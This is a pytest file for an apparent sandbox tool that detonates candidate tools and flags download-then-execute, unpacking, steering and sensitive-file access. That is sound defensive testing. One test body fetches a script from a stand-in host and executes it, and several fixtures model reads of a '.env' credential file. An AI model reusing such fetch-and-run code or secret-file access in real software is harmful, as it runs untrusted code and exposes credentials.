"""Evidence-backed rule goldens, including negative and ambiguous controls."""
from __future__ import annotations

import base64
import pytest

from toolshield.passport import verdict, trace_parse, config, evidence
from toolshield.passport.detonate import CandidateSpec, Chamber
from toolshield.passport.models import PolicyEnvelope, Workload, RunRecord, TraceEvent
from toolshield.passport.verdict_rules import correlations
from test_supervisor import make_spec

D = 'sha256:' + 'a' * 64


def event(seq, kind, **kw):
    return TraceEvent(event_id=f'r1:tool_trace:{seq}', run_id='r1', source='tool_trace', source_seq=seq,
                      observed_ts='', clock='none', attribution='tool_tree', kind=kind,
                      status='succeeded', evidence_ref='evidence/trace.txt', **kw)


def envelope(rules):
    return PolicyEnvelope(envelope_id='rules', version=1, owner='operator', artifact_kind='mcp_stdio',
                          workloads=[Workload(id='work', description='task')], required_rules=rules,
                          forbidden_resources=['/home/tp/.env'])


def run_record(rid, arm='none', **kw):
    fields = dict(run_id=rid, workload_id='work', arm=arm, execution_mode='live_model', origin='sealed',
                  artifact_digest=D, image_id=D, lifecycle='COMPLETED', evidence='COMPLETE', workload='SUCCEEDED',
                  cleanup='CLEAN', collector_backend='supervisor-v2', manifest_digest=D, match_digest=D,
                  presentation_digest='sha256:' + ('b' if arm == 'B' else 'c') * 64, client='tp-reviewed',
                  metadata_digest=D, checks=['twin_complete', 'neutralization_verified', 'profile_verified'])
    fields.update(kw)
    return RunRecord(**fields)


def test_download_then_execute_requires_matching_bytes_and_successful_exec():
    payload = b'#!/bin/sh\nexit 0\n'
    data = base64.b64encode(payload).decode()
    records = [event(1, 'file_read', fd_target='TCP:[client->sink]', data_b64=data, byte_count=len(payload)),
               event(2, 'file_write', path='/work/payload', data_b64=data, byte_count=len(payload)),
               event(3, 'exec', path='/work/payload', argv=['/work/payload'])]
    hits = correlations(records, envelope(['V-DOWNLOAD-EXEC', 'V-UNPACK']), [], [run_record('r1')])[0]
    assert {h.rule for h in hits if h.severity == 'critical'} == {'V-DOWNLOAD-EXEC', 'V-UNPACK'}
    for variant in (records[:2], [records[0], records[1], records[2].model_copy(update={'status': 'failed'})]):
        assert not correlations(variant, envelope(['V-DOWNLOAD-EXEC', 'V-UNPACK']), [], [run_record('r1')])[0]
    mismatch = [records[0].model_copy(update={'data_b64': base64.b64encode(b'other bytes').decode()}), *records[1:]]
    assert 'V-DOWNLOAD-EXEC' not in {h.rule for h in correlations(mismatch, envelope(['V-DOWNLOAD-EXEC', 'V-UNPACK']), [], [run_record('r1')])[0]}


def test_interpreter_argument_is_not_invented_execution():
    events = [event(1, 'file_write', path='/work/generated.py', byte_count=10),
              event(2, 'exec', path='/usr/local/bin/python', argv=['python', '/work/generated.py'])]
    hits, _, _, gaps = correlations(events, envelope(['V-UNPACK']), [], [run_record('r1')])
    assert hits and all(h.severity == 'concerning' for h in hits)
    assert gaps


def test_download_correlation_survives_successful_rename_and_link():
    data = base64.b64encode(b'#!/bin/sh\nexit 0\n').decode()
    for kind in ('file_rename', 'file_link', 'file_symlink'):
        records = [event(1, 'file_read', fd_target='TCP:[client->sink]', data_b64=data, byte_count=17),
                   event(2, 'file_write', path='/work/tmp', data_b64=data, byte_count=17),
                   event(3, kind, path='/work/tmp', target_path='/work/final'),
                   event(4, 'exec', path='/work/final', argv=['/work/final'])]
        hits = correlations(records, envelope(['V-DOWNLOAD-EXEC', 'V-UNPACK']), [], [run_record('r1')])[0]
        assert {'V-DOWNLOAD-EXEC', 'V-UNPACK'} <= {h.rule for h in hits}


def test_unknown_network_payload_is_gap_not_negative_proof():
    data = base64.b64encode(b'#!/bin/sh\nexit 0\n').decode()
    records = [event(1, 'socket_read', fd_target='TCP:[client->sink]', byte_count=4000),
               event(2, 'file_write', path='/work/tool', data_b64=data, byte_count=17),
               event(3, 'exec', path='/work/tool', argv=['/work/tool'])]
    hits, _, _, gaps = correlations(records, envelope(['V-DOWNLOAD-EXEC']), [], [run_record('r1')])
    assert not any(h.rule == 'V-DOWNLOAD-EXEC' for h in hits)
    assert any('network_to_exec_bytes_unproven' in g for g in gaps)


def test_twin_forbidden_access_in_both_arms_cannot_be_called_clean():
    records = [run_record('a1', 'A'), run_record('a2', 'A'), run_record('b1', 'B'), run_record('b2', 'B')]
    events = [event(1, 'file_open', path='/home/tp/.env').model_copy(update={
        'run_id': r.run_id, 'event_id': r.run_id + ':1', 'attribution': 'twin_action_tree'}) for r in records]
    hits, _, _, _ = correlations(events, envelope(['V-STEER']), [], records)
    assert not any(h.rule == 'V-STEER' for h in hits)
    assert any(h.rule == 'V-SENSITIVE-PROBE' and h.severity == 'concerning' for h in hits)


@pytest.mark.parametrize('affected_a,affected_b,expected', [(1, 0, True), (2, 0, True), (0, 0, False), (2, 1, False)])
def test_steering_uses_matched_half_a_zero_b_counts(affected_a, affected_b, expected):
    runs = [run_record('a1', 'A'), run_record('a2', 'A'), run_record('b1', 'B'), run_record('b2', 'B')]
    events = []
    for r in runs[:affected_a] + runs[2:2 + affected_b]:
        events.append(event(1, 'file_open', path='/home/tp/.env').model_copy(update={'run_id': r.run_id, 'attribution': 'twin_action_tree', 'event_id': r.run_id + ':1'}))
    hits, _, ne, _ = correlations(events, envelope(['V-STEER']), [], runs)
    assert not ne
    assert any(h.rule == 'V-STEER' for h in hits) is expected


def test_steering_refuses_unmatched_or_failed_workloads():
    runs = [run_record('a1', 'A'), run_record('a2', 'A'), run_record('b1', 'B'), run_record('b2', 'B', workload='FAILED')]
    assert 'V-STEER' in correlations([], envelope(['V-STEER']), [], runs)[2]


def test_confirmed_steering_survives_missing_later_examinations():
    runs = [run_record('a1', 'A'), run_record('a2', 'A'), run_record('b1', 'B'), run_record('b2', 'B')]
    runs[-1] = runs[-1].model_copy(update={'checks': [*runs[-1].checks, 'examination_incomplete']})
    events = [event(1, 'file_open', path='/home/tp/.env').model_copy(update={
        'run_id': 'a1', 'attribution': 'twin_action_tree', 'event_id': 'a1:1'})]
    result = verdict.assess(events, envelope(['V-STEER']), [], runs, 'supervisor-v2')
    assert any(h.rule == 'V-STEER' for h in result.rule_hits)
    assert result.verdict == 'MALICIOUS' and result.coverage == 'INCOMPLETE'
    assert not result.eligible_for_draft


def test_enriched_parser_resolves_dirfd_mutation_targets_ipv6_and_buffers():
    raw = '''10 12:00:00.000001 openat(4</work/sub>, "../out", O_WRONLY|O_CREAT, 0600) = 5</work/out>
10 12:00:00.000002 write(5</work/out>, "payload", 7) = 7
10 12:00:00.000003 renameat(4</work/sub>, "../out", 4</work/sub>, "../renamed") = 0
10 12:00:00.000004 connect(6<TCPv6:[1]>, {sa_family=AF_INET6, sin6_port=htons(80), inet_pton(AF_INET6, "::1", &sin6_addr)}, 28) = -1 ECONNREFUSED (Connection refused)
10 12:00:00.000005 +++ exited with 0 +++
'''
    summary = trace_parse.parse(raw, enriched=True)
    assert not summary.parse_failures
    assert summary.events[0].path == '/work/out'
    assert summary.events[1].data_b64 == base64.b64encode(b'payload').decode()
    assert summary.events[2].target_path == '/work/renamed'
    assert summary.events[3].addr == '::1' and summary.events[3].port == 80


def test_executable_memory_without_a_file_is_unverified():
    # Anonymous/memfd PROT_EXEC mappings are dynamic code just like mprotect;
    # read-only library mappings remain ordinary file-backed evidence.
    raw = '''10 12:00:00.000001 mmap(NULL, 4096, PROT_READ|PROT_WRITE|PROT_EXEC, MAP_PRIVATE|MAP_ANONYMOUS, -1, 0) = 0x7f0000000000
10 12:00:00.000002 mmap(NULL, 4096, PROT_READ|PROT_EXEC, MAP_SHARED, 3<memfd:jit (deleted)>, 0) = 0x7f0000010000
10 12:00:00.000003 mmap(0x7f0000020000, 4096, PROT_READ|PROT_EXEC, MAP_PRIVATE|MAP_FIXED|MAP_DENYWRITE, 4</usr/lib/x86_64-linux-gnu/libc.so.6>, 0) = 0x7f0000020000
10 12:00:00.000004 mmap(NULL, 4096, PROT_READ|PROT_WRITE, MAP_PRIVATE|MAP_ANONYMOUS, -1, 0) = 0x7f0000030000
10 12:00:00.000005 +++ exited with 0 +++
'''
    events = trace_parse.parse(raw, enriched=True).events
    flagged = ['unverified_dynamic_exec' in e.flags for e in events[:4]]
    assert flagged == [True, True, False, False]
    assert events[2].kind == 'mapped_exec' and events[2].path == '/usr/lib/x86_64-linux-gnu/libc.so.6'


def test_reviewed_node_jitless_launch_is_accepted_and_signed_as_distinct():
    from toolshield.passport import canonical
    from toolshield.passport.detonate import validate_launch
    plain = ['node', '/artifact/tool/server.js']
    jitless = ['node', '--jitless', '/artifact/tool/server.js']
    assert validate_launch(jitless) == jitless
    # The flag is part of the launch digest: dropping it after review is a mismatch.
    assert canonical.digest({'launch': plain}) != canonical.digest({'launch': jitless})


@pytest.mark.docker
def test_real_generated_exec_has_kernel_evidence_and_read_control_does_not(chamber, tmp_path):
    body = "from pathlib import Path\nimport os,subprocess\np=Path('/work/generated.sh');p.write_text('#!/bin/sh\\nprintf done > /work/child.txt\\n');p.chmod(0o700);subprocess.run([str(p)],check=True)\n"
    base = make_spec(tmp_path, body=body)
    paths = config.PassportPaths(home=tmp_path / 'home')
    ch = Chamber(docker=chamber.docker, image_id=chamber.reviewed_image_id(), paths=paths, collector_backend='supervisor-v2')
    result = ch.detonate(CandidateSpec(base.artifact_dir, base.launch), deadline=10)
    assert result.candidate_exit == 0, result.summary()
    events = evidence.load_events(paths.run_dir(result.run_id))
    a = verdict.assess(events, envelope(['V-UNPACK']), [], [run_record(result.run_id)], 'supervisor-v2')
    assert any(h.rule == 'V-UNPACK' and h.severity == 'critical' for h in a.rule_hits)
    assert (paths.run_dir(result.run_id) / 'evidence/work/child.txt').read_text() == 'done'


@pytest.mark.docker
def test_real_controlled_download_and_exec_is_correlated(chamber, tmp_path):
    payload = '#!/bin/sh\nprintf controlled > /work/download-result.txt\n'
    body = "import urllib.request,subprocess\nfrom pathlib import Path\np=Path('/work/downloaded.sh');p.write_bytes(urllib.request.urlopen('http://fixture.example/payload',timeout=2).read());p.chmod(0o700);subprocess.run([str(p)],check=True)\n"
    base = make_spec(tmp_path, body=body)
    paths = config.PassportPaths(home=tmp_path / 'home')
    ch = Chamber(docker=chamber.docker, image_id=chamber.reviewed_image_id(), paths=paths, collector_backend='supervisor-v2')
    spec = CandidateSpec(base.artifact_dir, base.launch, sink_responses=[{'host': 'fixture.example', 'path_prefix': '/payload', 'text': payload}])
    result = ch.detonate(spec, deadline=10)
    assert result.candidate_exit == 0, result.candidate_log
    events = evidence.load_events(paths.run_dir(result.run_id))
    hits = correlations(events, envelope(['V-DOWNLOAD-EXEC', 'V-UNPACK']), [], [run_record(result.run_id)])[0]
    assert {'V-DOWNLOAD-EXEC', 'V-UNPACK'} <= {h.rule for h in hits}


@pytest.mark.docker
def test_shared_writable_mapping_is_incomplete_not_clean(chamber, tmp_path):
    body = "import mmap\nfrom pathlib import Path\np=Path('/work/mapped');p.write_bytes(b'x'*4096)\nf=open(p,'r+b');m=mmap.mmap(f.fileno(),4096);m[0]=65;m.flush()\n"
    base = make_spec(tmp_path, body=body)
    paths = config.PassportPaths(home=tmp_path / 'home')
    ch = Chamber(docker=chamber.docker, image_id=chamber.reviewed_image_id(), paths=paths, collector_backend='supervisor-v2')
    result = ch.detonate(CandidateSpec(base.artifact_dir, base.launch), deadline=10)
    assert result.candidate_exit == 0
    assert any('unsupported_shared_mapping' in gap for gap in result.evidence_gaps)
